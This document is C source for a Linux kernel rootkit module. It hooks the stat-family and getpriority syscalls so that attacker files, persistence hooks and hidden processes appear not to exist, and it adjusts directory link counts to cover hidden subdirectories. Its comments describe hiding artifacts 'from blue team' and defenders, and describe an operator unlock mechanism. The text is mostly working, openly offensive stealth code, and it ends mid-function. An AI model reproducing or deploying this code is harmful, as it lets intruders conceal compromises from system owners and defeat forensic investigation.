#define NCH_NEED_TRIGGER   /* needed for _enc_trigger_secret in unlink_unlocked() */
#include "../include/core.h"
#include <linux/utsname.h>
#include "../ftrace/hook_helper.h"
#include "../include/nch_str.h"
#include "../include/hiding_stat.h"
#include "../include/nch_portable.h"
#include "../include/hidden_inodes.h"
#include "../include/clear_taint_dmesg.h"
#include "../include/hidden_pids.h"
#include "../include/hiding_directory_def.h"
#include "../include/boot_camouflage.h"
#include <asm/compat.h>
#include <linux/jiffies.h>
#include <linux/workqueue.h>
#include <linux/cred.h>
#include <linux/pid.h>
#include <linux/sched.h>


/* forward declarations — defined below, called early by should_hide_path() */
bool nch_unlock_active(void);
notrace static const char *nch_unlock_name(void);



#define PATH_BUF_SIZE 256
/* Match any path component (not the whole path string) against the hidden
 * patterns and the .cache_* artifact prefix. A hidden directory must hide
 * its descendants too: /tmp/jira_dir/visible_child is inside a hidden dir
 * even though its own basename is innocent. Component matching keeps
 * /var/lib/jira/config.xml hidden only because the parent component "jira"
 * itself matches; unrelated paths containing a pattern substring inside a
 * longer unrelated component (e.g. "notjirafile") are not falsely matched. */
static notrace bool path_component_matches_hidden(const char *path)
{
    const char *p = path;
    int i;

    if (!path)
        return false;
    while (*p) {
        const char *end;
        size_t len, nl, off, j;

        while (*p == '/')
            p++;
        if (!*p)
            break;
        end = strchr(p, '/');
        len = end ? (size_t)(end - p) : strlen(p);

        if (len >= 7 && p[0] == '.' && strncmp(p + 1, "cache_", 6) == 0)
            return true;

        for (i = 0; nch_patterns[i] != NULL; i++) {
            nl = strlen(nch_patterns[i]);
            if (nl == 0 || nl > len)
                continue;
            for (off = 0; off + nl <= len; off++) {
                j = 0;
                while (j < nl &&
                       tolower((unsigned char)p[off + j]) ==
                       tolower((unsigned char)nch_patterns[i][j]))
                    j++;
                if (j == nl)
                    return true;
            }
        }
        if (!end)
            break;
        p = end + 1;
    }
    return false;
}

/*
 * HARDENED_USERCOPY on Ubuntu 5.4/5.15 panics in strncpy_from_user() when
 * the destination is a stack buffer that the frame-based object-size check
 * cannot validate (ftrace-hooked callers confuse the stack frame walker).
 * Use __getname()/putname() which allocates from the names_cache slab —
 * usercopy whitelists slab allocations unconditionally.
 */
/* Resolve any user path (absolute, relative, with //, /./, /../ or symlink
 * components) to its canonical absolute form. Returns false when the path
 * does not exist yet, in which case callers keep the raw string (creation). */
notrace noinline bool nch_canon_path(int dfd, const char __user *upath,
                                     char *buf, size_t bufsz)
{
    struct path path;
    char *tmp;
    bool ok = false;

    if (!upath || !buf || bufsz == 0)
        return false;
    if (user_path_at(dfd, upath, LOOKUP_FOLLOW, &path) != 0)
        return false;
    tmp = __getname();
    if (tmp) {
        char *r = d_path(&path, tmp, PATH_MAX);
        if (!IS_ERR(r) && r != tmp) {
            size_t l = strlen(r);
            if (l < bufsz) {
                memcpy(buf, r, l + 1);
                ok = true;
            }
        }
        __putname(tmp);
    }
    path_put(&path);
    return ok;
}

/* Decision on one path string (raw or canonical). */
static notrace bool hide_path_str(const char *buf, bool unlocked)
{
    bool ret = false;
    int pid;

    /*
     * Whole-file secrets: /proc/kcore, /proc/vmallocinfo, /proc/vmcore.
     *
     * This function only ever sees a path string, so the test is name plus
     * context, not inode. The inode form lives on the open side
     * (is_blocked_proc_file in clear_taint_dmesg.c), where a struct file is
     * available; here the context check is what keeps a same-named file in
     * /tmp readable. Matching on the bare name hid innocent files (measured:
     * /tmp/kcntl/kcore was denied while armed) and missed /dev/core, which
     * resolves to the kcore inode without a /proc path.
     */
    {
        const char *bn2 = strrchr(buf, '/');
        const char *base = bn2 ? bn2 + 1 : buf;
        if (nch_proc_secret_name(base)) {
            /* Only the procfs entries, not same-named files elsewhere: the
             * canonical form carries the mount path, so /tmp/x/kcore stays
             * readable. A /dev/core literal used to sit here and was dead
             * code — it could only run when the basename was already
             * "kcore", while /dev/core's basename is "core". The devtmpfs
             * alias is covered where a struct file exists
             * (is_blocked_proc_file, open.c's handle path), not by string.
             *
             * v9.19: substring "/proc/" anywhere is NOT a proc path —
             * kernel header trees contain .../include/config/arch/proc/
             * and that directory names made rm -rf of the source tree fail
             * (rmdir ENOENT on the hidden entry). The path must START with
             * /proc/ (or be /proc itself). */
            if (strncmp(buf, "/proc/", 6) == 0)
                return true;
        }
    }

    /* v6.18: pattern-hidden initrd backup must stay stat-able, else
     * cp/mv/[ -f ] (incl. our own uninstall restore) fail with ENOENT
     * while open() still works. */
    if (strstr(buf, "/boot/initrd.img-") != NULL)
        return ret;
    /* Same reason for our own payload/hook/unlock files: they carry the
     * pattern in their names but must stay stat-able for shell tooling. */
    /* v8.8 (CP-2): previously allowed ANY caller to stat .cache_ files via
     * direct path — defenders could read /var/lib/.cache_sysdata directly.
     * Now: only processes in hidden_pids (operator tools running as hidden)
     * get the exemption; all others see the path as hidden. */
    if (strstr(buf, "/var/lib/.cache_") != NULL) {
        if (unlocked ||
            is_hidden_pid(current->pid) || is_hidden_pid(current->tgid))
            return ret; /* operator window / hidden tooling — allow */
        ret = true;  /* everyone else — hide */
        return ret;
    }
    /* Persistence artifacts — hidden from blue team unless unlock is active.
     * Check BEFORE the /etc/initramfs/ exemption so that our specific hooks
     * (zz-netcore, 59-blk-cache-sync, etc.) are hidden even under that path.
     *   kmod-net-mgr  systemd service for 4.4 persistence path
     * zz-netcore is comm-scoped: run-parts/update-initramfs/mkinitramfs
     * must discover the initramfs post-update hook while armed, everyone
     * else sees it hidden (nch_zz_netcore_visible).
     * Also hide the derived unlock file itself (no information leak). */
    {
        const char *bname = strrchr(buf, '/');
        const char *name  = bname ? bname + 1 : buf;
        if (!unlocked &&
            (strcmp(name, nch_paf_3()) == 0 ||
             strcmp(name, nch_paf_4()) == 0 ||
             strncmp(name, nch_paf_6(), 12) == 0 ||
             (strlen(name) == 8 && strncmp(name, nch_unlock_name(), 8) == 0 &&
              strncmp(buf, "/var/lib/.", 10) == 0))) {
            ret = true;
            return ret;
        }
        /* zz-netcore: hidden from everyone but the initramfs tooling comms
         * (run-parts/update-initramfs/mkinitramfs) and the unlock window. */
        if (!unlocked && !nch_zz_netcore_visible() &&
            nch_is_zz_netcore(name)) {
            ret = true;
            return ret;
        }
    }
    if (strstr(buf, "/etc/initramfs/") != NULL)
        return ret;

    /* Basename starting with .cache_ catches rootkit artifacts not covered by
     * nch_patterns (.cache_ld in /dev/shm, .cache_sys/.cache_unlock/.cache_kmod
     * under /var/lib). The /var/lib/.cache_ and /etc/initramfs/ exemptions
     * above keep stager/uninstall paths stat-able for internal tooling. */
    {
        /* A relative (dirfd) name has no '/': treat the whole string as
         * the basename, matching should_hide_path_kern(). */
        const char *bname = strrchr(buf, '/');
        bname = bname ? bname + 1 : buf;
        if (!unlocked && bname[0] == '.' &&
            strncmp(bname + 1, "cache_", 6) == 0) {
            ret = true;
            return ret;
        }
    }

    /* Unlock token exposes pattern hits for operator cleanup/upgrade.
     * Component-wise matching hides descendants of a hidden directory
     * (and a hidden dir's own trailing-slash form), consistent with the
     * kernel-string twin below. */
    if (!unlocked && path_component_matches_hidden(buf)) {
        ret = true;
        return ret;
    }

    if (!strncmp(buf, "/proc/", 6)) {
        const char *after = buf + 6;
        char pid_buf[16] = {0};
        int j = 0;

        while (j < (int)sizeof(pid_buf) - 1 &&
               after[j] &&
               after[j] >= '0' && after[j] <= '9') {
            pid_buf[j] = after[j];
            j++;
        }
        pid_buf[j] = '\0';

        if (kstrtoint(pid_buf, 10, &pid) < 0)
            return ret;

        if (j > 0 && (is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid))) {
            if (pid == (int)task_tgid_vnr(current))
                return ret;
            ret = true;
            return ret;
        }
    }

    return ret;
}

notrace noinline
bool should_hide_path_at(int dfd, const char __user *pathname)
{
    char *buf, *canon;
    long copied;
    bool ret;

    if (!pathname)
        return false;

    buf = __getname();
    if (!buf)
        return false;

    copied = strncpy_from_user(buf, pathname, PATH_MAX - 1);
    if (copied < 0) {
        __putname(buf);
        return false;
    }
    buf[PATH_MAX - 1] = '\0';
    /* Evaluate BOTH the raw name and the canonical target and OR them:
     * a symlink whose name matches a hidden pattern must stay hidden, and
     * //, /./, /../ or symlinks that resolve INTO a hidden path must hide. */
    bool unlocked = nch_unlock_active();

    ret = hide_path_str(buf, unlocked);
    if (!ret) {
        canon = __getname();
        if (canon) {
            if (nch_canon_path(dfd, pathname, canon, PATH_MAX))
                ret = hide_path_str(canon, unlocked);
            __putname(canon);
        }
    }
    __putname(buf);
    return ret;
}

notrace noinline bool should_hide_path(const char __user *pathname)
{
    return should_hide_path_at(AT_FDCWD, pathname);
}

/*
 * Kernel-string twin of should_hide_path (P6/F2, kprobe backend).
 *
 * The user-path version __getname()+strncpy_from_user — both sleepable,
 * fine for ftrace syscall context, ILLEGAL in a kprobe/kretprobe handler.
 * This twin takes the path as KERNEL memory (struct filename->name from
 * getname_flags' return) and runs the same decision using pure string
 * ops only (strstr/strrchr/strncmp/kstrtoint — all atomic-safe).
 *
 * NOTE: getname_flags feeds every path-based syscall (open, stat,
 * execve, unlink...), so hiding here hides consistently across all of
 * them — the rootkit's intended behavior.
 */
/* Kernel-internal path maintenance (nch_unlink_file's do_unlinkat) must
 * reach the file it just staged/exec'd: the namei filter returns ENOENT
 * for .cache_* otherwise (observed on 4.4: unlink rc=-2, file pinned
 * ETXTBSY until reboot). Scoped flag, set only around the module's own
 * unlink call. */
static DEFINE_PER_CPU(int, nch_unlink_bypass);
notrace void nch_unlink_bypass_enter(void)  { this_cpu_inc(nch_unlink_bypass); }
notrace void nch_unlink_bypass_leave(void)  { this_cpu_dec(nch_unlink_bypass); }
static notrace bool nch_unlink_bypass_active(void)
{ return this_cpu_read(nch_unlink_bypass) > 0; }

static notrace bool should_hide_path_kern_impl(const char *kpath, bool atomic)
{
    int pid;
    char *clean = NULL;
    char clean_buf[PATH_BUF_SIZE];

    if (!kpath)
        return false;
    if (nch_unlink_bypass_active())
        return false;

    /* d_path appends " (deleted)" to an unlinked-but-open file's path;
     * the suffix would break every basename/substring match below and
     * re-expose a hidden file that a hidden caller unlinked while it
     * stayed mapped (maps/smaps/numa_maps read it back). Match against
     * the stripped copy; the original stays untouched for the caller. */
    {
        static const char nch_del_suffix[] = " (deleted)";
        const size_t dlen = sizeof(nch_del_suffix) - 1;
        const size_t plen = strlen(kpath);

        if (plen > dlen &&
            strcmp(kpath + plen - dlen, nch_del_suffix) == 0) {
            if (atomic) {
                /* Kprobe/kretprobe callers run with preemption disabled:
                 * __getname() can sleep. Use a bounded stack view of the
                 * deleted suffix; clean stays NULL so the __putname()
                 * cleanup paths below are no-ops. */
                if (plen - dlen < sizeof(clean_buf)) {
                    memcpy(clean_buf, kpath, plen - dlen);
                    clean_buf[plen - dlen] = '\0';
                    kpath = clean_buf;
                }
            } else {
                clean = __getname();
                if (clean) {
                    memcpy(clean, kpath, plen - dlen);
                    clean[plen - dlen] = '\0';
                    kpath = clean;
                }
                /* alloc failure: fall through on the suffixed path —
                 * availability first, same fail-open rule as maps. */
            }
        }
    }

    /* Whole-file proc secrets, same as hide_path_str(). The kprobe backend
     * (<4.17) resolves the stat family through this twin, so without this
     * gate stat of /proc/kcore succeeded while read was denied. */
    {
        const char *sbase = strrchr(kpath, '/');
        if (sbase && strncmp(kpath, "/proc/", 6) == 0 &&
            nch_proc_secret_name(sbase + 1)) {
            if (clean)
                __putname(clean);
            return true;
        }
    }

    if (strstr(kpath, "/boot/initrd.img-") != NULL) {
        if (clean)
            __putname(clean);
        return false;
    }
    /* v8.8 (CP-2): same pid-gate as should_hide_path() — only hidden
     * operator processes may access .cache_ files directly. */
    if (strstr(kpath, "/var/lib/.cache_") != NULL) {
        if (is_hidden_pid(current->pid) || is_hidden_pid(current->tgid)) {
            if (clean)
                __putname(clean);
            return false; /* hidden operator — allow */
        }
        if (nch_unlock_cached_state()) {
            if (clean)
                __putname(clean);
            return false; /* unlock window — allow (cached: atomic ctx) */
        }
        if (clean)
            __putname(clean);
        return true;     /* everyone else — hide */
    }
    /* v8.10: mirror should_hide_path() explicit persistence name checks.
     * Check BEFORE /etc/initramfs/ exemption so the persistence hooks are
     * hidden even under that path. zz-netcore stays visible only to the
     * initramfs tooling comms. On kernel 4.4 (kprobe backend), nch_patterns
     * do not cover these. */
    {
        const char *kbn = strrchr(kpath, '/');
        const char *kname = kbn ? kbn + 1 : kpath;
        if (!nch_unlock_cached_state() &&
            (strcmp(kname, nch_paf_3()) == 0 ||
             strcmp(kname, nch_paf_4()) == 0 ||
             strncmp(kname, nch_paf_6(), 12) == 0)) {
            if (clean)
                __putname(clean);
            return true;
        }
        if (!nch_unlock_cached_state() && !nch_zz_netcore_visible() &&
            nch_is_zz_netcore(kname)) {
            if (clean)
                __putname(clean);
            return true;
        }
    }
    if (strstr(kpath, "/etc/initramfs/") != NULL) {
        if (clean)
            __putname(clean);
        return false;
    }

    {
        /* A dirfd-relative name has no '/': treat the whole string as the
         * basename, same as hide_path_str(). */
        const char *bname = strrchr(kpath, '/');
        bname = bname ? bname + 1 : kpath;
        if (!nch_unlock_cached_state() && bname[0] == '.' &&
            strncmp(bname + 1, "cache_", 6) == 0) {
            if (clean)
                __putname(clean);
            return true;
        }
    }

    if (!nch_unlock_cached_state() && path_component_matches_hidden(kpath)) {
        if (clean)
            __putname(clean);
        return true;
    }

    if (!strncmp(kpath, "/proc/", 6)) {
        const char *after = kpath + 6;
        char pid_buf[16] = {0};
        int j = 0;

        while (j < (int)sizeof(pid_buf) - 1 &&
               after[j] &&
               after[j] >= '0' && after[j] <= '9') {
            pid_buf[j] = after[j];
            j++;
        }
        pid_buf[j] = '\0';

        if (kstrtoint(pid_buf, 10, &pid) < 0) {
            if (clean)
                __putname(clean);
            return false;
        }

        if (j > 0 && (is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid))) {
            if (clean)
                __putname(clean);
            if (pid == (int)task_tgid_vnr(current))
                return false;
            return true;
        }
    }

    if (clean)
        __putname(clean);
    return false;
}

notrace bool should_hide_path_kern(const char *kpath)
{
    return should_hide_path_kern_impl(kpath, false);
}

notrace bool should_hide_path_kern_atomic(const char *kpath)
{
    return should_hide_path_kern_impl(kpath, true);
}

/* Resolved-dentry backstop for the kprobe tier (<4.17): after lookup,
 * path hooks may be bypassed by a symlink alias or a dirfd/cwd relative
 * path. Walk the procfs dentry chain to the outermost numeric PID
 * component (the PID directory directly under /proc), then apply the same
 * hidden-PID predicate and self exemption as hide_path_str(). Atomic-safe:
 * pure pointer/name reads, no allocation or sleeping. */
notrace bool nch_dentry_hidden_proc_pid(const struct dentry *dentry)
{
    const struct dentry *cur = dentry;
    const struct dentry *top_child = NULL;
    const char *name;
    struct super_block *sb;
    char buf[16];
    int pid = 0, j = 0, depth = 0;

    if (!dentry)
        return false;
    sb = dentry->d_sb;
    if (!sb || !sb->s_type || !sb->s_type->name ||
        strcmp(sb->s_type->name, "proc") != 0)
        return false;

    /* Only a numeric dentry directly under the procfs root is a PID
     * directory. Numeric components deeper in procfs (e.g. /proc/irq/3
     * or /proc/sys/net/.../0) must never be mistaken for a hidden PID. */
    while (cur && depth++ < 64) {
        const struct dentry *parent = cur->d_parent;

        if (!parent || parent == cur)
            break;
        if (parent->d_parent == parent) {
            top_child = cur;
            break;
        }
        cur = parent;
    }
    if (!top_child)
        return false;
    name = top_child->d_name.name;
    if (!name || name[0] < '0' || name[0] > '9')
        return false;
    while (j < (int)sizeof(buf) - 1 &&
           name[j] >= '0' && name[j] <= '9') {
        buf[j] = name[j];
        j++;
    }
    buf[j] = '\0';
    if (j == 0 || name[j] != '\0' ||
        kstrtoint(buf, 10, &pid) != 0)
        return false;
    if (pid == (int)task_tgid_vnr(current))
        return false;
    return is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid);
}

static notrace noinline int count_hidden_subdirs(const char __user *pathname_user)
{
    char *pathbuf;
    char *child;
    long copied;
    int i, cnt = 0;
    struct path p;
    int ret;

    if (!pathname_user)
        return 0;

    pathbuf = __getname();
    if (!pathbuf)
        return 0;
    child = __getname();
    if (!child) {
        __putname(pathbuf);
        return 0;
    }

    copied = strncpy_from_user(pathbuf, pathname_user, PATH_MAX - 1);
    if (copied <= 0)
        goto out;
    pathbuf[PATH_MAX - 1] = '\0';

    if (pathbuf[0] && pathbuf[strlen(pathbuf) - 1] == '/')
        pathbuf[strlen(pathbuf) - 1] = '\0';


    for (i = 0; nch_patterns[i] != NULL; i++) {
        if (snprintf(child, PATH_MAX, "%s/%s", pathbuf, nch_patterns[i]) >= PATH_MAX)
            continue;

        ret = kern_path(child, LOOKUP_FOLLOW, &p);
        if (ret == 0) {
            if (S_ISDIR(d_inode(p.dentry)->i_mode))
                cnt++;
            path_put(&p);
        }
    }

    for (i = 0; i < hidden_count; i++) {
        int hp = nch_hidden_pid_at(i);
        if (hp <= 0)
            continue;
        if (snprintf(child, PATH_MAX, "%s/%d", pathbuf, hp) >= PATH_MAX)
            continue;
        ret = kern_path(child, LOOKUP_FOLLOW, &p);
        if (ret == 0) {
            if (S_ISDIR(d_inode(p.dentry)->i_mode))
                cnt++;
            path_put(&p);
        }
    }

out:
    __putname(child);
    __putname(pathbuf);
    return cnt;
}

static notrace noinline void adjust_user_stat_nlink(const char __user *pathname_user, void __user *user_stat, size_t stat_size, bool is_statx)
{
    int hidden_cnt;
    void *kbuf;

    if (!user_stat || !pathname_user)
        return;

    /* HARDENED_USERCOPY (Ubuntu 5.4/5.15): stack buffers passed to
     * copy_to_user/copy_from_user from ftrace-hooked callers fail the
     * frame-based object-size check. Use one kmalloc'd buffer sized for
     * the largest stat variant, shared by all branches below. */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,11,0)
    kbuf = kmalloc(sizeof(struct statx), GFP_KERNEL);
#else
    kbuf = kmalloc(sizeof(struct stat), GFP_KERNEL);
#endif
    if (!kbuf)
        return;

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,11,0)
    if (is_statx) {
        struct statx *kstx = kbuf;
        if (copy_from_user(kstx, user_stat, sizeof(*kstx)))
            goto out;
        if (bc_statx_hit(kstx->stx_ino, kstx->stx_dev_major,
                         kstx->stx_dev_minor)) {
            bc_statx_fix(kstx);
            copy_to_user(user_stat, kstx, sizeof(*kstx));
            goto out;
        }
        if (!S_ISDIR(kstx->stx_mode))
            goto out;
        hidden_cnt = count_hidden_subdirs(pathname_user);
        if (hidden_cnt <= 0)
            goto out;
        if (kstx->stx_nlink > (u64)hidden_cnt)
            kstx->stx_nlink -= (u64)hidden_cnt;
        else
            kstx->stx_nlink = 1;
        copy_to_user(user_stat, kstx, sizeof(*kstx));
        goto out;
    }
#endif

    if (stat_size == sizeof(struct stat)) {
        struct stat *kst = kbuf;
        if (copy_from_user(kst, user_stat, sizeof(*kst)))
            goto out;
        if (bc_stat_hit((u64)kst->st_ino, (u64)kst->st_dev)) {
            bc_stat_fix(kst);
            copy_to_user(user_stat, kst, sizeof(*kst));
            goto out;
        }
        if (!S_ISDIR(kst->st_mode))
            goto out;
        hidden_cnt = count_hidden_subdirs(pathname_user);
        if (hidden_cnt <= 0)
            goto out;
        if (kst->st_nlink > (unsigned long)hidden_cnt)
            kst->st_nlink -= (unsigned long)hidden_cnt;
        else
            kst->st_nlink = 1;
        copy_to_user(user_stat, kst, sizeof(*kst));
        goto out;
    }

    if (stat_size == 96) {
        /* ia32 struct stat64: 96 bytes, fields fixed by value not by ABI */
        struct nch_stat64_ia32 *k64 = kbuf;
        if (copy_from_user(k64, user_stat, 96))
            goto out;
        if (bc_stat_hit((u64)k64->st_ino, (u64)k64->st_dev)) {
            bc_stat_fix64_ia32(k64);
            copy_to_user(user_stat, k64, 96);
            goto out;
        }
        if (!S_ISDIR(k64->st_mode))
            goto out;
        hidden_cnt = count_hidden_subdirs(pathname_user);
        if (hidden_cnt <= 0)
            goto out;
        if (k64->st_nlink > (u32)hidden_cnt)
            k64->st_nlink -= (u32)hidden_cnt;
        else
            k64->st_nlink = 1;
        copy_to_user(user_stat, k64, 96);
        goto out;
    }

    if (stat_size == sizeof(struct compat_stat)) {
        struct compat_stat *kcs = kbuf;
        if (copy_from_user(kcs, user_stat, sizeof(*kcs)))
            goto out;
        if (bc_stat_hit((u64)kcs->st_ino, (u64)kcs->st_dev)) {
            bc_stat_fix_compat(kcs);
            copy_to_user(user_stat, kcs, sizeof(*kcs));
            goto out;
        }
        if (!S_ISDIR(kcs->st_mode))
            goto out;
        hidden_cnt = count_hidden_subdirs(pathname_user);
        if (hidden_cnt <= 0)
            goto out;
        if (kcs->st_nlink > (compat_nlink_t)hidden_cnt)
            kcs->st_nlink -= (compat_nlink_t)hidden_cnt;
        else
            kcs->st_nlink = 1;
        copy_to_user(user_stat, kcs, sizeof(*kcs));
        goto out;
    }

/* struct stat64 is only declared for arches that have a distinct 64-bit
 * stat (sparc/alpha/sh/...). On x86_64 sizeof(struct stat) covers it, and
 * including <asm/stat.h> does not provide it for the compat path. Guard on
 * the arch so a missing declaration is not a build error. */
#if defined(CONFIG_KALLSYMS) && (defined(__sparc__) || defined(__alpha__) || \
                                 defined(__sh__) || defined(__s390x__))
    if (stat_size == sizeof(struct stat64)) {
        struct stat64 *kst64 = kbuf;
        if (copy_from_user(kst64, user_stat, sizeof(*kst64)))
            goto out;
        if (!S_ISDIR(kst64->st_mode))
            goto out;
        hidden_cnt = count_hidden_subdirs(pathname_user);
        if (hidden_cnt <= 0)
            goto out;
        if (kst64->st_nlink > (unsigned long)hidden_cnt)
            kst64->st_nlink -= (unsigned long)hidden_cnt;
        else
            kst64->st_nlink = 1;
        copy_to_user(user_stat, kst64, sizeof(*kst64));
        goto out;
    }
#endif

out:
    kfree(kbuf);
}


#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,11,0)
static asmlinkage long (*real_sys_statx)(const struct pt_regs *);
static asmlinkage long (*real_sys_statx32)(const struct pt_regs *);
#endif
static asmlinkage long (*real_sys_lstat)(const struct pt_regs *);
static asmlinkage long (*real_sys_lstat32)(const struct pt_regs *);
static asmlinkage long (*real_sys_stat)(const struct pt_regs *);
static asmlinkage long (*real_sys_stat32)(const struct pt_regs *);
static asmlinkage long (*real_sys_newstat)(const struct pt_regs *);
static asmlinkage long (*real_sys_newstat32)(const struct pt_regs *);
static asmlinkage long (*real_sys_newlstat)(const struct pt_regs *);
static asmlinkage long (*real_sys_newlstat32)(const struct pt_regs *);

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,11,0)
static notrace asmlinkage long hooked_sys_statx(const struct pt_regs *regs)
{
    int dfd = (int)regs->di;
    const char __user *pathname = (const char __user *)regs->si;
    long ret;

    if (should_hide_path_at(dfd, pathname))
        return -ENOENT;

    /* The two whole-file secrets are not pattern names, so they need their
     * own gate here too: statx(tmp-symlink-to-kcore) succeeded while open()
     * on the same target was denied. */
    if (is_blocked_proc_path(pathname))
        return -ENOENT;

    ret = real_sys_statx(regs);
    if (ret != 0)
        return ret;

#if defined(CONFIG_X86_64)
    adjust_user_stat_nlink(pathname, (void __user *)regs->r8, 0, true);
#else
    adjust_user_stat_nlink(pathname, (void __user *)regs->cx, 0, true);
#endif

    return ret;
}
#endif


#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,11,0)
static notrace asmlinkage long hooked_sys_statx32(const struct pt_regs *regs)
{
    int dfd = (int)regs->bx;
    const char __user *pathname = (const char __user *)regs->cx;
    long ret;

    if (should_hide_path_at(dfd, pathname))
        return -ENOENT;

    if (is_blocked_proc_path(pathname))
        return -ENOENT;

    ret = real_sys_statx32(regs);
    if (ret != 0)
        return ret;

    /* ia32 statx ABI: dfd=ebx, path=ecx, flags=edx, mask=esi, buf=edi. */
    adjust_user_stat_nlink(pathname, (void __user *)regs->di, 0, true);

    return ret;
}
#endif


static notrace asmlinkage long hooked_sys_stat(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->di;
    long ret;

    if (should_hide_path(pathname))
        return -ENOENT;

    ret = real_sys_stat(regs);
    if (ret != 0)
        return ret;

#if defined(CONFIG_X86_64)
    adjust_user_stat_nlink(pathname, (void __user *)regs->si, sizeof(struct stat), false);
#else
    adjust_user_stat_nlink(pathname, (void __user *)regs->bx, sizeof(struct stat), false);
#endif

    return ret;
}

static notrace asmlinkage long hooked_sys_stat32(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->bx;

    if (should_hide_path(pathname))
        return -ENOENT;

    /* __ia32_sys_stat receives struct __old_kernel_stat (32 bytes) on
     * x86 (__ARCH_WANT_OLD_STAT): deny only, never write a larger struct. */
    return real_sys_stat32(regs);
}

static notrace asmlinkage long hooked_sys_lstat(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->di;
    long ret;

    if (should_hide_path(pathname))
        return -ENOENT;

    ret = real_sys_lstat(regs);
    if (ret != 0)
        return ret;

#if defined(CONFIG_X86_64)
    adjust_user_stat_nlink(pathname, (void __user *)regs->si, sizeof(struct stat), false);
#else
    adjust_user_stat_nlink(pathname, (void __user *)regs->bx, sizeof(struct stat), false);
#endif

    return ret;
}

static notrace asmlinkage long hooked_sys_lstat32(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->bx;

    if (should_hide_path(pathname))
        return -ENOENT;
    /* __old_kernel_stat (32 bytes) on x86 — deny only. */
    return real_sys_lstat32(regs);
}

static notrace asmlinkage long hooked_sys_newstat(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->di;
    long ret;

    if (should_hide_path(pathname))
        return -ENOENT;

    ret = real_sys_newstat(regs);
    if (ret != 0)
        return ret;

#if defined(CONFIG_X86_64)
    adjust_user_stat_nlink(pathname, (void __user *)regs->si, sizeof(struct stat), false);
#else
    adjust_user_stat_nlink(pathname, (void __user *)regs->bx, sizeof(struct stat), false);
#endif

    return ret;
}

static notrace asmlinkage long hooked_sys_newstat32(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->bx;

    if (should_hide_path(pathname))
        return -ENOENT;
    /* x86 __ARCH_WANT_OLD_STAT: this stub receives __old_kernel_stat
     * (32 bytes); never copy a larger compat_stat over it. */
    return real_sys_newstat32(regs);
}

static notrace asmlinkage long hooked_sys_newlstat(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->di;
    long ret;

    if (should_hide_path(pathname))
        return -ENOENT;

    ret = real_sys_newlstat(regs);
    if (ret != 0)
        return ret;

#if defined(CONFIG_X86_64)
    adjust_user_stat_nlink(pathname, (void __user *)regs->si, sizeof(struct stat), false);
#else
    adjust_user_stat_nlink(pathname, (void __user *)regs->bx, sizeof(struct stat), false);
#endif

    return ret;
}

static notrace asmlinkage long hooked_sys_newlstat32(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->bx;

    if (should_hide_path(pathname))
        return -ENOENT;
    /* x86 __ARCH_WANT_OLD_STAT: this stub receives __old_kernel_stat
     * (32 bytes); never copy a larger compat_stat over it. */
    return real_sys_newlstat32(regs);
}

static asmlinkage long (*real_sys_getpriority)(const struct pt_regs *);
static asmlinkage long (*real_sys_getpriority32)(const struct pt_regs *);

static notrace asmlinkage long hooked_sys_getpriority32(const struct pt_regs *regs)
{
    int which = (int)regs->bx;
    int who = (int)regs->cx;

    if (which == PRIO_PROCESS) {
        if (is_hidden_pid(who) || is_child_pid(who) || pid_is_thread(who))
            return -ESRCH;
    }
    return real_sys_getpriority32(regs);
}

static notrace asmlinkage long hooked_sys_getpriority(const struct pt_regs *regs)
{
    int which = regs->di;
    int who = regs->si;

    if (which == PRIO_PROCESS) {
        if (is_hidden_pid(who) || is_child_pid(who) || pid_is_thread(who))
            return -ESRCH;
    }

    return real_sys_getpriority(regs);
}

static asmlinkage long (*real_sys_newfstatat)(const struct pt_regs *);

static notrace asmlinkage long hooked_sys_newfstatat(const struct pt_regs *regs)
{
    int dfd = (int)regs->di;
    const char __user *pathname = (const char __user *)regs->si;
    long ret;

    if (should_hide_path_at(dfd, pathname))
        return -ENOENT;

    ret = real_sys_newfstatat(regs);
    if (ret != 0)
        return ret;

#if defined(CONFIG_X86_64)
    adjust_user_stat_nlink(pathname, (void __user *)regs->dx, sizeof(struct stat), false);
#else
    adjust_user_stat_nlink(pathname, (void __user *)regs->bx, sizeof(struct stat), false);
#endif

    return ret;
}

static asmlinkage long (*real_compat_sys_newstat)(const struct pt_regs *);
static asmlinkage long (*real_compat_sys_newlstat)(const struct pt_regs *);

static notrace asmlinkage long hooked_compat_sys_newstat(const struct pt_regs *regs)
{
    const char __user *pathname = (const char __user *)regs->bx;
    long ret;

    if (should_hide_path(pathname))
        return -ENOENT;
    ret = real_compat_sys_newstat(regs);
    if (ret != 0)
        return ret;
    adjust_user_stat_nlink(pathname, (void __user *)regs->cx,
                           sizeof(struct compat_stat), false);
    return ret;
}

static notrace asmlinkage long hooked_compat_sys_newlstat(const struct pt_regs *regs)
{
    const char __user *pathname = (const char __user *)regs->bx;
    long ret;

    if (should_hide_path(pathname))
        return -ENOENT;
    ret = real_compat_sys_newlstat(regs);
    if (ret != 0)
        return ret;
    adjust_user_stat_nlink(pathname, (void __user *)regs->cx,
                           sizeof(struct compat_stat), false);
    return ret;
}

static asmlinkage long (*real_sys_newfstatat32)(const struct pt_regs *);
static asmlinkage long (*real_sys_stat64_32)(const struct pt_regs *);
static asmlinkage long (*real_sys_lstat64_32)(const struct pt_regs *);
static asmlinkage long (*real_sys_fstatat64_32)(const struct pt_regs *);

static notrace asmlinkage long hooked_sys_stat64_32(const struct pt_regs *regs)
{
    const char __user *pathname = (const char __user *)regs->bx;
    long ret;

    if (should_hide_path_at(AT_FDCWD, pathname))
        return -ENOENT;
    ret = real_sys_stat64_32(regs);
    if (ret != 0)
        return ret;
